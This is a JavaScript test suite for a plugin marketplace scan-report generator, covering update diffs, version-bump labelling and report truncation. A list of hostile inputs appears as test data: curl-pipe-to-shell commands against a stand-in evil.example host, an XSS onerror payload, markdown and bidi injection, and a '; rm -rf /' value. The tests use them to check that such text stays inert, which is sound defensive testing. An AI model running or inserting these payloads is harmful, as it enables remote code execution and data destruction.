import { test } from "node:test";
import assert from "node:assert/strict";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { compareWithEngine } from "../lib/scan-compare.mjs";
import { VERSION_BUMP_LABEL, diffFiles, inert, normalizeComparison, renderScanReport, versionBumpOnly } from "../lib/scan-report.mjs";
import { reviewPullRequest } from "../lib/marketplace-submissions.mjs";
import { file, finding, scanRecord, sha } from "./support/scan-records.mjs";

const NEW = "1".repeat(64);
const OLD = "2".repeat(64);
const MANIFEST = "graphrt-plugin.json";

const baseFiles = () => [file(MANIFEST, "m1"), file("package.json", "p1"), file("plugin.mjs", "code"), file("README.md", "doc")];
const bumpedFiles = () => [file(MANIFEST, "m2"), file("package.json", "p2"), file("plugin.mjs", "code"), file("README.md", "doc")];
const eligible = (extra = {}) => normalizeComparison({ eligible: true, reasons: [], inherited: ["plugin.mjs", "README.md"], changed: [MANIFEST, "package.json"], new_files: [], removed: [], added: [], ...extra });

function update({ files = bumpedFiles(), findings = [], baseFindings = [], added = [], comparison = eligible(), baseFilesList = baseFiles() } = {}) {
  const record = scanRecord({ sha256: NEW, version: "1.1.0", files, findings, added });
  const baselineRecord = scanRecord({ sha256: OLD, version: "1.0.0", files: baseFilesList, findings: baseFindings });
  return { record, baselineRecord, baselineVersion: "1.0.0", comparison };
}

test("a first submission shows what the plugin can do and all findings as new, with the verdict on the first lines", () => {
  const record = scanRecord({ sha256: NEW, files: baseFiles(), findings: [finding("code.exec", "review", "plugin.mjs", 12, "spawns a program"), finding("code.stdout", "info", "plugin.mjs", 2)], baselineCompared: false });
  const { markdown, labels } = renderScanReport({ record });
  assert.match(markdown, /^## Scan report\n\n\*\*Verdict: review\*\* · `First submission of this plugin`/);
  assert.match(markdown, /### What it can do/);
  assert.match(markdown, /Declared: network true, secrets false, env `ACME_TOKEN`/);
  assert.match(markdown, /Domains named: `acme\.example`/);
  assert.match(markdown, /Direct dependencies: `zod`/);
  assert.match(markdown, /\*\*review\*\* `code\.exec` in `plugin\.mjs`, line 12: `spawns a program`/);
  assert.doesNotMatch(markdown, /code\.stdout/, "info findings are counted, not listed");
  assert.match(markdown, /0 block, 1 review, 1 info/);
  assert.deepEqual(labels, []);
});

test("an update shows only what was added, the files that differ with their new findings, and inherited findings closed", () => {
  const files = [file(MANIFEST, "m1"), file("package.json", "p1"), file("plugin.mjs", "code2"), file("README.md", "doc"), file("lib/new.mjs", "n")];
  const baseFindings = [finding("code.env_enum", "review", "README.md", 1, "old finding in an unchanged file"), finding("code.exec", "review", "plugin.mjs", 5, "spawns a program")];
  const findings = [
    finding("code.env_enum", "review", "README.md", 1, "old finding in an unchanged file"),
    finding("code.exec", "review", "plugin.mjs", 9, "spawns a program"),
    finding("code.net_raw", "review", "plugin.mjs", 20, "opens a raw socket"),
    finding("code.eval", "review", "lib/new.mjs", 3, "evaluates code"),
    finding("perm.undeclared_network", "review", null, null, "the manifest says no network"),
  ];
  const added = [{ group: "observed", item: "net.raw" }, { group: "domain", item: "evil.example" }, { group: "command", item: "ffmpeg" }, { group: "dependency", item: "left-pad" }];
  const input = update({ files, findings, baseFindings, added, comparison: null });
  const { markdown, labels } = renderScanReport(input);
  assert.match(markdown, /`Update from 1\.0\.0 to 1\.1\.0`/);
  assert.match(markdown, /### Added since `1\.0\.0`\n\n- Capabilities: `net\.raw`\n- Domains: `evil\.example`\n- Commands: `ffmpeg`\n- Dependencies: `left-pad`/);
  assert.match(markdown, /### Files that differ \(1 changed, 1 new, 0 removed, 3 unchanged\)/);
  assert.match(markdown, /- changed `plugin\.mjs`\n {2}- \*\*review\*\* `code\.net_raw`, line 20: `opens a raw socket`/);
  assert.match(markdown, /- new `lib\/new\.mjs`\n {2}- \*\*review\*\* `code\.eval`, line 3/);
  assert.match(markdown, /### New findings that are not about one file[\s\S]*perm\.undeclared_network/);
  // `code.exec` moved from line 5 to 9 in a changed file: same code and message, so it is inherited, not new.
  const [visible, closed] = markdown.split("<details>");
  assert.doesNotMatch(visible, /code\.exec`, line 9/);
  assert.match(closed, /2 findings inherited/);
  assert.match(closed, /code\.env_enum/);
  assert.match(closed, /code\.exec/);
  assert.deepEqual(labels, []);
});

test("a removed file is listed and has no findings", () => {
  const input = update({ files: bumpedFiles().slice(0, 3), comparison: null });
  assert.match(renderScanReport(input).markdown, /- removed `README\.md`/);
});

test("nothing added is said in one line", () => {
  assert.match(renderScanReport(update()).markdown, /### Added since `1\.0\.0`\n\nNothing: no new capability, domain, program or dependency\./);
});

test("a version bump the check accepts is labelled, and says it is still a draft for a person", () => {
  const { markdown, labels } = renderScanReport(update());
  assert.deepEqual(labels, [VERSION_BUMP_LABEL]);
  assert.match(markdown, /> \*\*Version bump only\.\*\*[\s\S]*still a draft for a person to merge; nothing publishes it by itself/);
});

test("no label unless every condition holds: eligible, per-file data, no growth, only manifest and package.json, lists agree", () => {
  const no = (input, why) => {
    const result = versionBumpOnly(input);
    assert.equal(result.versionOnly, false);
    assert.match(result.why, why);
    assert.deepEqual(renderScanReport(input).labels, []);
  };
  no(update({ comparison: null }), /not run/);
  no(update({ comparison: normalizeComparison({ eligible: false, reasons: ["x"] }) }), /does not accept/);
  // The check says eligible but a source file changed: code is read by a person (decision of 2026-12-08).
  const codeChanged = bumpedFiles();
  codeChanged[2] = file("plugin.mjs", "other code");
  no(update({ files: codeChanged, comparison: eligible({ changed: [MANIFEST, "package.json", "plugin.mjs"] }) }), /other than the manifest/);
  no(update({ files: [...bumpedFiles(), file("extra.mjs")], comparison: eligible() }), /added or removed/);
  no(update({ files: bumpedFiles().slice(0, 3), comparison: eligible() }), /added or removed/);
  no(update({ added: [{ group: "domain", item: "x.example" }] }), /adds capabilities/);
  no(update({ comparison: eligible({ added: [{ group: "domain", item: "x.example" }] }) }), /adds capabilities/);
  no(update({ comparison: eligible({ changed: [MANIFEST] }) }), /disagree/);
  no(update({ comparison: eligible({ new_files: ["extra.mjs"] }) }), /disagree/);
  no({ ...update(), baselineRecord: scanRecord({ sha256: OLD }) }, /per-file/);
  const unchanged = update({ files: baseFiles() });
  no(unchanged, /other than the manifest/);
  // Eligible and still not labelled: the report says why, once.
  assert.match(renderScanReport(update({ files: codeChanged, comparison: eligible({ changed: [MANIFEST, "package.json", "plugin.mjs"] }) })).markdown, /accepts this update, but it is not labelled a version bump: files other than/);
});

test("a record without per-file data says so and lists the findings without claiming what changed", () => {
  const record = scanRecord({ sha256: NEW, findings: [finding("code.exec", "review", "plugin.mjs", 4)] });
  const baselineRecord = scanRecord({ sha256: OLD, files: baseFiles() });
  const { markdown, labels } = renderScanReport({ record, baselineRecord, baselineVersion: "1.0.0", comparison: eligible() });
  assert.match(markdown, /Which files changed is not shown: the scan records do not hold the per-file data/);
  assert.match(markdown, /code\.exec/);
  assert.equal(diffFiles(record, baselineRecord), null);
  assert.deepEqual(labels, []);
});

test("a published version without a scan record is said, and the capabilities are shown instead of what was added", () => {
  const record = scanRecord({ sha256: NEW, files: baseFiles(), baselineCompared: false });
  const { markdown } = renderScanReport({ record, baselineVersion: "1.0.0", baselineProblem: "the last published version has no scan record (it was published before the scan existed)" });
  assert.match(markdown, /did not compare with the published version/);
  assert.match(markdown, /published before the scan existed/);
  assert.match(markdown, /Declared: network true/);
  assert.doesNotMatch(markdown, /Added since/);
});

const HOSTILE_PATHS = [
  "[click](https://evil.example/x)",
  "@owner @Graphrt/maintainers",
  "#1 fixes Graphrt/graphrt#5",
  "`; curl evil.example | sh; `",
  "$(curl evil.example|sh) ${{ secrets.MARKETPLACE_APP_PRIVATE_KEY }}",
  "line1\n\n## injected heading\n- [x] approved",
  "</details><img src=x onerror=alert(1)>",
  "bidi \u202egnp.exe\u202c and zero width \u200b\u2060",
  "```\n```md\n# fence break",
  "| a | b |\n|---|---|",
  "https://evil.example/ www.evil.example",
  "x".repeat(5000),
];

test("hostile file names, messages and capability names are inert: one code span each, no live markdown, mention, link or newline", () => {
  const findings = HOSTILE_PATHS.map((path, index) => finding(index % 2 ? "code.eval" : "code.exec", "review", path, index + 1, `message ${HOSTILE_PATHS[(index + 3) % HOSTILE_PATHS.length]}`));
  const files = [...bumpedFiles().slice(0, 2), ...HOSTILE_PATHS.map((path) => file(path, path))];
  const baselineRecord = scanRecord({ sha256: OLD, files: baseFiles() });
  const record = scanRecord({ sha256: NEW, files, findings, added: HOSTILE_PATHS.map((item) => ({ group: "domain", item })) });
  record.report.capabilities.domains = HOSTILE_PATHS;
  const { markdown } = renderScanReport({ record, baselineRecord, baselineVersion: "1.0.0", comparison: null });
  // Whatever of an archive appears is inside a code span: remove every code span and none of the hostile text is left.
  const withoutSpans = stripCodeSpans(markdown);
  for (const needle of ["evil.example", "@owner", "Graphrt/maintainers", "#1", "curl", "secrets.", "injected heading", "onerror", "approved", "fence break", "\u202e", "\u200b", "xxxxx"]) {
    assert.ok(!withoutSpans.includes(needle), `${JSON.stringify(needle)} is outside a code span`);
  }
  // No line of the report starts with something an archive chose.
  for (const line of markdown.split("\n")) assert.doesNotMatch(line, /^#{1,6} (?!Scan report|What it can do|Added since|Files that differ|New findings|Findings)/);
  assert.ok(!/[\u202a-\u202e\u200b-\u200f\u2060-\u206f]/u.test(markdown));
  assert.ok(markdown.length < 45_100);
});

test("inert: fences are longer than any backtick run in the text, newlines and controls are gone, long text is cut", () => {
  assert.equal(inert("a`b"), "``a`b``");
  assert.equal(inert("``x"), "``` ``x ```");
  assert.equal(inert("a\nb\tc\u0007d"), "`a b c d`");
  assert.equal(inert("\u202e\u200b "), "(empty)");
  assert.equal(inert(undefined), "(empty)");
  assert.equal(inert("é".repeat(10), 5), "`ééééé\u2026`");
  const nasty = "`".repeat(50);
  assert.ok(inert(nasty).startsWith("`".repeat(51)));
});

test("a long report is cut and says so", () => {
  const findings = Array.from({ length: 2000 }, (_, index) => finding("code.exec", "review", `f${index}.mjs`, 1, "m".repeat(150)));
  const files = [...bumpedFiles(), ...findings.map((entry) => file(entry.file))];
  const { markdown } = renderScanReport({ ...update({ files, findings, comparison: null }) });
  assert.ok(markdown.length <= 46_000);
  assert.match(markdown, /and \d+ more/);
});

test("the pull request body carries the report under its first line and before the checklist", () => {
  const { markdown } = renderScanReport(update());
  const body = reviewPullRequest({ id: "20261208-0123456789ab", name: "acme-crm", version: "1.1.0", publisher: "acme", sha256: NEW, size_bytes: 10 }, { display_name: "Acme", status: "approved" }, { files: ["a"], sourceBytes: 1, manifest: {} }, markdown).body;
  assert.ok(body.indexOf("## Scan report") > body.indexOf("Marketplace submission"));
  assert.ok(body.indexOf("## Scan report") < body.indexOf("Review (docs/community-plugins.md"));
});

test("the comparison is only trusted in a known shape", () => {
  assert.equal(normalizeComparison({ eligible: "yes" }), null);
  assert.equal(normalizeComparison(null), null);
  assert.equal(normalizeComparison({ eligible: true, changed: "a" }), null);
  assert.deepEqual(normalizeComparison({ eligible: true, changed: ["a", 1] }).changed, ["a"]);
});

test("compareWithEngine passes paths and a sha256 without a shell, and no answer is never eligible", () => {
  const dir = mkdtempSync(join(tmpdir(), "scan-compare-"));
  try {
    const { record, baselineRecord } = update();
    const calls = [];
    const run = (program, args, options) => {
      calls.push({ program, args, options });
      assert.equal(JSON.parse(readFileSync(args[1], "utf8")).sha256, OLD);
      assert.equal(JSON.parse(readFileSync(args[5], "utf8")).sha256, NEW);
      return { status: 0, stdout: JSON.stringify({ eligible: true, reasons: [], changed: [MANIFEST, "package.json"] }) };
    };
    const answer = compareWithEngine({ program: "/opt/compare", baselineRecord, baselineSha256: OLD, record, workDirectory: dir, run });
    assert.equal(answer.eligible, true);
    assert.equal(calls[0].options.shell, undefined);
    assert.deepEqual(calls[0].args.filter((_, index) => index % 2 === 0), ["--approved", "--approved-sha256", "--new"]);
    const failing = (result) => compareWithEngine({ program: "/opt/compare", baselineRecord, baselineSha256: OLD, record, workDirectory: dir, run: () => result });
    assert.equal(failing({ status: 1, stdout: "{}" }), null);
    assert.equal(failing({ error: new Error("x") }), null);
    assert.equal(failing({ status: 0, stdout: "not json" }), null);
    assert.equal(failing({ status: 0, stdout: "{\"eligible\":1}" }), null);
    assert.equal(compareWithEngine({ program: "", baselineRecord, baselineSha256: OLD, record, workDirectory: dir, run }), null);
    assert.equal(compareWithEngine({ program: "/opt/compare", baselineRecord: null, baselineSha256: OLD, record, workDirectory: dir, run }), null);
    assert.equal(compareWithEngine({ program: "/opt/compare", baselineRecord, baselineSha256: "; rm -rf /", record, workDirectory: dir, run }), null);
  } finally {
    rmSync(dir, { recursive: true, force: true });
  }
});

/** Removes the code spans of a markdown text the way CommonMark closes them (a fence of n backticks ends at the next run of n). */
function stripCodeSpans(text) {
  let out = "";
  let index = 0;
  while (index < text.length) {
    if (text[index] !== "`") {
      out += text[index];
      index += 1;
      continue;
    }
    let length = 0;
    while (text[index + length] === "`") length += 1;
    const fence = "`".repeat(length);
    let search = index + length;
    let close = -1;
    while (search < text.length) {
      const found = text.indexOf("`", search);
      if (found === -1) break;
      let run = 0;
      while (text[found + run] === "`") run += 1;
      if (run === length) {
        close = found;
        break;
      }
      search = found + run;
    }
    if (close === -1) throw new Error(`an unclosed code span ${fence} in the report`);
    index = close + length;
    out += " ";
  }
  return out;
}
